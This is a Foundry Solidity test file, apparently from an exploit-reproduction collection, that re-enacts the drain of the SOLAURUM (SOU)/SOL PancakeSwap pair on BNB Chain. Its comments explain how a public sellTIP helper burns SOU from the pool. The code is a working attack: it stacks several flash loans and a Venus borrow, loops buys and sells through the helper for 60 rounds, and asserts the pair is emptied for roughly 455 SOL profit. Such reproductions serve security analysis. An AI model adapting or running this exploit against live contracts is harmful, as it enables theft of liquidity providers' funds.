// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import {Test} from "forge-std/Test.sol";

// SOLAURUM (SOU) pair-reserve drain PoC (BNB Chain, 2026-12-15). Offline suite.
//
// Reproduces the realized loss end to end on a localhost anvil fork warmed from the archive.
// Every protocol call is a typed call on the real BSC contracts in the snapshot: the PancakeSwap
// V3 flash loans, the Venus mint/borrow, the V2 flash-swap, the PancakeRouter swaps, the SOU token
// and its public sell helper. The only cheats are deal()/vm.label in the negative control; the
// exploit path uses no deal.
//
// @KeyInfo - Total Lost : 486.88 SOL (BEP-20 SOL, the whole SOL reserve of the SOU/SOL pair; attacker kept 455.87 SOL + 47.62 USDT)
// Attacker : https://bscscan.com/address/0xc0c1c58095b3cc11a0181d7cd33e5173871572fc
// Attack Contract : https://bscscan.com/address/0x860a7e9bc059b7109053cac9526340f2919768a8
// Vulnerable Contract : https://bscscan.com/address/0xff1abf9b7302e7f5a56c97e94335f544f5200ae9 (SOLAURUM / SOU, contract name TIPToken)
// Attack Tx : https://bscscan.com/tx/0x76a23482f33377b58703e5adc3a717f06431758f0a91069047b69145a3ccef54
//
// @Analysis
// The sell helper 0xcb3c6c78... exposes sellTIP(uint256) (selector 0x8a153473) to anyone. Each call pulls the
// caller's SOU, sends 3% to the mining side and 3% to a fee wallet, sells the remaining 94% into the SOU/SOL pair
// through the PancakeSwap router with the SOL going to the caller, and then calls SOU.burnFromPool() for about 94%
// of what was just sold. burnFromPool() transfers that SOU from the pair to 0xdead and syncs the pair, so the pair's
// SOU reserve ends up close to where it was before the sale while the SOL paid for that sale is gone. Sells therefore
// lower the pair's SOL at an almost-unchanged SOU reserve.
//
// The attack gathers 26,000 SOL (Venus loan + four PancakeSwap V3 flash loans + one V2 flash-swap), then alternates
// buys of SOU on the pair with sells through the helper. Each round keeps the attacker's SOL roughly constant while
// cutting the pair's SOU reserve ~15%; after enough rounds the SOU in hand dwarfs the pair's reserve and selling it
// takes the pair's SOL. The pair's SOL reserve goes from 486.88 SOL to ~0. Everything is repaid in reverse order and
// the attacker keeps +455.869510619154324920 SOL and +47.617919208101164266 USDT.

interface ISOUERC20 {
    function balanceOf(
        address account
    ) external view returns (uint256);
    function approve(
        address spender,
        uint256 amount
    ) external returns (bool);
    function transfer(
        address to,
        uint256 amount
    ) external returns (bool);
}

interface ISOUV3Pool {
    function flash(
        address recipient,
        uint256 amount0,
        uint256 amount1,
        bytes calldata data
    ) external;
}

interface ISOUV2Pair {
    function swap(
        uint256 amount0Out,
        uint256 amount1Out,
        address to,
        bytes calldata data
    ) external;
}

interface ISOUVToken {
    function mint(
        uint256 mintAmount
    ) external returns (uint256);
    function borrow(
        uint256 borrowAmount
    ) external returns (uint256);
    function repayBorrow(
        uint256 repayAmount
    ) external returns (uint256);
    function redeemUnderlying(
        uint256 redeemAmount
    ) external returns (uint256);
}

interface ISOUComptroller {
    function enterMarkets(
        address[] calldata vTokens
    ) external returns (uint256[] memory);
}

interface ISOUSellHelper {
    function sellTIP(
        uint256 amount
    ) external;
}

interface ISOURouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract SOLAURUM_exp is Test {
    ISOUERC20 constant USDT = ISOUERC20(0x55d398326f99059fF775485246999027B3197955);
    ISOUERC20 constant SOL = ISOUERC20(0x570A5D26f7765Ecb712C0924E4De545B89fD43dF);
    ISOUERC20 constant SOU = ISOUERC20(0xFF1abf9B7302E7F5A56C97E94335F544F5200Ae9);
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant SOU_SOL_PAIR = 0x1f4496498bc9D81740233B1A5D55d5bEe1516B72;
    ISOUSellHelper constant SELL_HELPER = ISOUSellHelper(0xCB3c6c789f905370cc6ee7D6FCa3600239d06FE5);
    ISOURouter constant ROUTER = ISOURouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

    // Funding legs of the attack transaction, in the order they are opened.
    ISOUV3Pool constant V3_USDT = ISOUV3Pool(0x92b7807bF19b7DDdf89b706143896d05228f3121); // token0 = USDT
    ISOUV3Pool constant V3_SOL_A = ISOUV3Pool(0xbFFEc96e8f3b5058B1817c14E4380758Fada01EF); // token0 = SOL
    ISOUV3Pool constant V3_SOL_B = ISOUV3Pool(0x9F5a0AD81Fe7fD5dFb84EE7A0CFb83967359BD90); // token1 = SOL
    ISOUV3Pool constant V3_SOL_C = ISOUV3Pool(0x1E4600929Edf7F36B4A7eAc4C7571057D82a246c); // token0 = SOL
    ISOUV2Pair constant V2_SOL = ISOUV2Pair(0x5a98daF16469A07484195Db68b52BcFA23aD09bB); // token0 = SOL
    ISOUVToken constant vUSDT = ISOUVToken(0xfD5840Cd36d94D7229439859C0112a4185BC0255);
    ISOUVToken constant vSOL = ISOUVToken(0xBf515bA4D1b52FFdCeaBF20d31D705Ce789F2cEC);
    ISOUComptroller constant VENUS = ISOUComptroller(0xfD36E2c2a6789Db23113685031d7F16329158384);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 139_480_298);
        vm.label(address(SOL), "SOL");
        vm.label(address(SOU), "SOU");
        vm.label(address(USDT), "USDT");
        vm.label(SOU_SOL_PAIR, "SOU/SOL pair");
        vm.label(address(SELL_HELPER), "SOU sell helper");
        vm.label(address(ROUTER), "PancakeRouter");
    }

    function testExploit() public {
        uint256 solBefore = SOL.balanceOf(address(this));
        uint256 usdtBefore = USDT.balanceOf(address(this));
        uint256 pairSolBefore = SOL.balanceOf(SOU_SOL_PAIR);

        V3_USDT.flash(address(this), 600_000 ether, 0, "");

        emit log_named_decimal_uint("Pair SOL before", pairSolBefore, 18);
        emit log_named_decimal_uint("Pair SOL after", SOL.balanceOf(SOU_SOL_PAIR), 18);
        uint256 solProfit = SOL.balanceOf(address(this)) - solBefore;
        uint256 usdtProfit = USDT.balanceOf(address(this)) - usdtBefore;
        emit log_named_decimal_uint("Attacker SOL profit", solProfit, 18);
        emit log_named_decimal_uint("Attacker USDT profit", usdtProfit, 18);
        // The attack transaction took 455.869510619154324920 SOL and 47.617919208101164266 USDT and left ~0 SOL
        // in the pair. This PoC sizes its own trades, so it lands within 0.1 SOL of that.
        assertLt(SOL.balanceOf(SOU_SOL_PAIR), 0.1 ether, "pair not drained");
        assertApproxEqAbs(solProfit, 455_869_510_619_154_324_920, 0.1 ether, "SOL profit differs");
        assertApproxEqAbs(usdtProfit, 47_617_919_208_101_164_266, 0.1 ether, "USDT profit differs");
    }

    // Negative control: the SAME entry (buy SOU on the pair, sell it back through the helper) run as ONE benign
    // round trip, WITHOUT the repeated buy/sell drain loop that compounds the reserve burn. A single round trip only
    // pays the swap and token fees, so it cannot profit. This isolates the repeated sellTIP()/burnFromPool() drain as
    // the sole source of the attacker's gain. Cheat-OK: the capital is dealt instead of flash-borrowed because the
    // benign path has nothing to repay with.
    function testControl_SingleRoundTripNoProfit() public {
        deal(address(SOL), address(this), 50 ether);
        uint256 solBefore = SOL.balanceOf(address(this));
        SOL.approve(address(ROUTER), type(uint256).max);
        SOU.approve(address(SELL_HELPER), type(uint256).max);

        _buy(50 ether);
        // Sell everything bought back through the helper exactly once (no loop, no buy-backs).
        SELL_HELPER.sellTIP(SOU.balanceOf(address(this)));

        int256 net = int256(SOL.balanceOf(address(this))) - int256(solBefore);
        emit log_named_decimal_int("control net SOL (single round trip)", net, 18);
        assertLt(SOL.balanceOf(address(this)), solBefore, "benign round trip should not profit");
    }

    // PancakeSwap V3 flash callback: the four V3 legs are told apart by the calling pool.
    function pancakeV3FlashCallback(
        uint256 fee0,
        uint256 fee1,
        bytes calldata
    ) external {
        if (msg.sender == address(V3_USDT)) {
            USDT.approve(address(vUSDT), type(uint256).max);
            require(vUSDT.mint(600_000 ether) == 0, "Venus mint failed");
            address[] memory markets = new address[](1);
            markets[0] = address(vUSDT);
            VENUS.enterMarkets(markets);
            require(vSOL.borrow(8000 ether) == 0, "Venus borrow failed");

            V3_SOL_A.flash(address(this), 8000 ether, 0, "");

            SOL.approve(address(vSOL), type(uint256).max);
            require(vSOL.repayBorrow(8000 ether) == 0, "Venus repay failed");
            require(vUSDT.redeemUnderlying(600_000 ether) == 0, "Venus redeem failed");
            // 2 SOL are sold to cover the USDT flash fee.
            address[] memory path = new address[](3);
            path[0] = address(SOL);
            path[1] = WBNB;
            path[2] = address(USDT);
            SOL.approve(address(ROUTER), type(uint256).max);
            ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                2 ether, 0, path, address(this), block.timestamp
            );
            USDT.transfer(address(V3_USDT), 600_000 ether + fee0);
        } else if (msg.sender == address(V3_SOL_A)) {
            V3_SOL_B.flash(address(this), 0, 5000 ether, "");
            SOL.transfer(address(V3_SOL_A), 8000 ether + fee0);
        } else if (msg.sender == address(V3_SOL_B)) {
            V3_SOL_C.flash(address(this), 3500 ether, 0, "");
            SOL.transfer(address(V3_SOL_B), 5000 ether + fee1);
        } else if (msg.sender == address(V3_SOL_C)) {
            V2_SOL.swap(1500 ether, 0, address(this), hex"01");
            SOL.transfer(address(V3_SOL_C), 3500 ether + fee0);
        } else {
            revert("unknown pool");
        }
    }

    // PancakeSwap V2 flash-swap callback: all 26,000 SOL are in hand here.
    function pancakeCall(
        address,
        uint256,
        uint256,
        bytes calldata
    ) external {
        require(msg.sender == address(V2_SOL), "only the V2 pair");
        _drainPair();
        // 1,500 SOL plus the 0.25% swap fee.
        SOL.transfer(address(V2_SOL), uint256(1500 ether) * 10_000 / 9975 + 1);
    }

    // Own strategy, not the attacker's amounts. Two facts read from the attack transaction drive it:
    //   - a buy on the pair leaves the buyer about 4% of the SOU that leaves the pair, the rest is burned or taxed,
    //     so a buy shrinks the pair's SOU reserve without touching the SOU the buyer already holds;
    //   - a sellTIP() sells into the pair and then burns about 94% of the sold SOU from the pair, so the SOL paid
    //     out is gone while the pair's SOU reserve barely grows.
    // Selling a little and buying back with the SOL just received therefore keeps the SOL where it was, costs few
    // SOU, and cuts the pair's SOU reserve by about 15% each round. After 60 rounds the SOU in hand is thousands
    // of times the pair's reserve, and selling it takes the pair's SOL.
    function _drainPair() internal {
        SOL.approve(address(ROUTER), type(uint256).max);
        SOU.approve(address(SELL_HELPER), type(uint256).max);

        _buy(SOL.balanceOf(address(this)));

        for (uint256 i = 0; i < 60; i++) {
            uint256 solBefore = SOL.balanceOf(address(this));
            SELL_HELPER.sellTIP(SOU.balanceOf(SOU_SOL_PAIR) / 5);
            _buy(SOL.balanceOf(address(this)) - solBefore);
        }

        // Sell what is left, half of it at a time.
        for (uint256 i = 0; i < 8; i++) {
            uint256 left = SOU.balanceOf(address(this));
            SELL_HELPER.sellTIP(i == 7 ? left : left / 2);
        }
    }

    function _buy(
        uint256 solIn
    ) internal {
        address[] memory path = new address[](2);
        path[0] = address(SOL);
        path[1] = address(SOU);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(solIn, 0, path, address(this), block.timestamp);
    }
}
